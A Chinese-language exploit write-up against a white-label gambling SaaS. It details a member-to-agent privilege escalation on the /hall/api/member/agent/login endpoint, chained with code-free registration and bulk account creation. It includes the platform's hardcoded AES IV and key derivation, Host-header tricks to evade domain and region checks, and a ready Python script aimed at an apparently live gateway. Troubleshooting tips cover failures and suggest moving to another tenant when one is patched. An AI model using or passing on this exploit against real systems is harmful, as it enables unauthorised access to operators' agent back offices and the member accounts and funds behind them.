# 白标博彩 SaaS 代理后台登录 /hall/api/member/agent/login 缺代理角色校验（member → agent 垂直越权）

## 0. 结论先行

`/hall/api/member/agent/login` 只验证「用户名 + 口令」，**不校验 `isAgent` / `account_type` / `agentId`**。
一个 `account_type=2`、`isAgent=false` 的普通会员账号提交 `loginType=1` 就返回 `code=1`，并下发
`session_key` + `jwt_token`，配 `vip.<domain>/agent/` 即进入代理后台。

与同站两条打法串联后形成完整链：
`/hall/api/member/register`（缺 verificationCode 必填，任意手机号无码注册真实会员）
→ `/hall/api/agent/promote/createAccountV2`（批量造号）
→ 本条 `member/agent/login`（普通会员换代理后台会话）。

## 1. 前置条件

1. 已知租户 `siteCode`（如 2555）与 API 域名（大厅同源 /hall 网关）。
2. 拿到该租户前端公开的 `staticToken`：首页 bundle grep `staticToken`，或 `getSysInfo` 返回值里的 `token`。
3. 摸清请求协议（本类站第一道坎，不加密直接调不通）：
   - 关键接口（agent/login）走 **json_cipher 信封**：`Content-Type: application/json`、`x-data-mode: json_cipher`，
     外层 `{"encryptString":"<base64(AES-128-CBC(内层json))>"}`；
   - 另一类接口（register/getSysInfo）走 `x-data-mode: chipher` + `Content-Type: text/plain`，body 为裸 base64 密文；
   - 两者同一套 key/IV：`IV=5421698523412578`，`key = md5(T + md5(T))[2:18]`（T=staticToken，取 hex 的 2..17，共 16 字符）；
   - `timestamp`/`time` 一律用**秒**；
   - 响应体是裸 AES-128-CBC 密文（同 key/IV），必须先解密。
   - 先用 `getSysInfo` 做一次正对照：能解出 `code=1` 才说明 key/IV/编码都对。
4. `Host: localhost`（或任意白名单 Host）+ `siteCode: <租户>` 可跳过域名/地域限制；代理后台请求再补
   `Referer: https://vip.<domain>/agent/`、`Origin: https://vip.<domain>/agent/`。
5. 需要一个**普通会员**账号：可用 `/hall/api/member/register` 免短信码注册，或经
   `/hall/api/agent/promote/createAccountV2` 造号。先确认它是 `account_type=2`、`isAgent=false`。

## 2. 复现步骤

### 2.1 基线：确认账号不是代理（否则证明不了越权）

```
POST /hall/api/member/reportPc        （或 agentInfo 类接口）
→ isAgent=false、agentId=10005、account_type=2
```

`agentId=10005` 是默认占位值，说明该号只是被挂在一个普通代理位下，本身不是代理。

### 2.2 主请求：非代理账号登录代理后台

```
POST /hall/api/member/agent/login?currency=CNY&language=en&platformType=5&osType=0
Host: localhost
siteCode: <租户，如 2555>
Content-Type: application/json
x-data-mode: json_cipher
Referer: https://vip.<domain>/agent/
Origin:  https://vip.<domain>/agent/

{"encryptString":"<base64(AES-128-CBC(下面这坨json))>"}
```

加密前的内层 JSON：

```json
{
  "loginType": 1,
  "username": "<会员登录名，如 zzx161205 或注册返回的数字 username>",
  "userpass": "<口令>",
  "geeToken": "disabled",
  "domain": "<站点域名>",
  "version": 8,
  "time": <秒级时间戳>
}
```

预期响应（解密后）：

```json
{"code":1,"msg":"返回成功","data":{
  "session_key":"5ea04ae5381ff02a2c831794421979045620325",
  "jwt_token":"eyJ...",
  "username":504277703,
  "account_type":2,
  "...":"..."
}}
```

判据三连：`code=1` + `data.session_key` 非空 + `data.account_type=2`（会员而非代理）。

### 2.3 闭环：用该会话进代理后台前端

```
GET https://vip.<domain>/agent/
→ HTTP 200，约 99 KB HTML，含 data-is-agent-pc=1、data-template-type=agent
```

把 `session_key` / `jwt_token` 注入前端 localStorage/Cookie 后，代理后台各 /hall/api/agent/* 接口即按该会话鉴权。

## 3. 判据与反证

| 观察 | 含义 |
|---|---|
| member 号（isAgent=false, account_type=2）login → code=1 + session_key | **越权成立**：缺角色判定 |
| 同一号 reportPc/agentInfo 回显 isAgent=false、agentId=10005 | 排除「它其实是代理」的解释 |
| vip.&lt;domain&gt;/agent/ 匿名或带该会话 GET → 200 + data-is-agent-pc=1 | 后台前端入口在位，会话可直接用 |
| 多个不同 member 号（zr 系列 platformId、+86 手机号）都 code=1 | 不是单号数据异常，是接口级缺陷 |

## 4. 参考脚本（Python3 + requests + pycryptodome）

```python
import base64, hashlib, json, time, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

API   = "https://9.v298.com"          # 大厅 /hall 网关
SITE  = "2555"
TOKEN = "<staticToken>"               # 前端 bundle / getSysInfo 的 token
IV    = b"5421698523412578"
USER, PASS = "<member_name>", "<password>"

def key(t=TOKEN):
    h = hashlib.md5(t.encode()).hexdigest()
    return hashlib.md5((t + h).encode()).hexdigest()[2:18].encode()

def enc_str(obj):
    pt = json.dumps(obj, separators=(",", ":")).encode()
    ct = AES.new(key(), AES.MODE_CBC, IV).encrypt(pad(pt, 16))
    return base64.b64encode(ct).decode()

def dec(raw):
    raw = raw.strip()
    try:    ct = base64.b64decode(raw)
    except Exception: ct = raw.encode()
    return unpad(AES.new(key(), AES.MODE_CBC, IV).decrypt(ct), 16).decode()

Q = "?currency=CNY&language=en&platformType=5&osType=0"
H = {"Host": "localhost", "siteCode": SITE,
     "Content-Type": "application/json", "x-data-mode": "json_cipher",
     "Referer": "https://vip.<domain>/agent/",
     "Origin":  "https://vip.<domain>/agent/"}

inner = {"loginType": 1, "username": USER, "userpass": PASS,
         "geeToken": "disabled", "version": 8, "time": int(time.time())}
r = requests.post(API + "/hall/api/member/agent/login" + Q,
                  data=json.dumps({"encryptString": enc_str(inner)}),
                  headers=H, timeout=20, verify=False)
print(json.loads(dec(r.text)))   # 期望 code=1 + session_key + account_type=2
```

## 5. 常见失败原因

- 返回乱码 / `code=9110` 一类 → staticToken、siteCode、IV/key 或信封模式（chipher vs json_cipher）取错；先拿 `getSysInfo` 验解密链路。
- 400/415 → 少 `x-data-mode: json_cipher` 或 `Content-Type` 不是 application/json（本条接口不接受 text/plain 裸密文）。
- 返回「账号或密码错误」→ `loginType=1` 是用户名分支，用注册返回的数字 `username` 或会员登录名，不要传手机号格式。
- 404/405 → 该租户没有代理模块（页面无 /agent/ 静态域），换租户。
- 200 但 code≠1 → 该租户确实补了角色校验（对照 reportPc 的 isAgent 值），此时本条不成立。
- 走系统代理落到别的边缘/租户 → 校验失败或非预期站点，直连并保持 `Host` 头。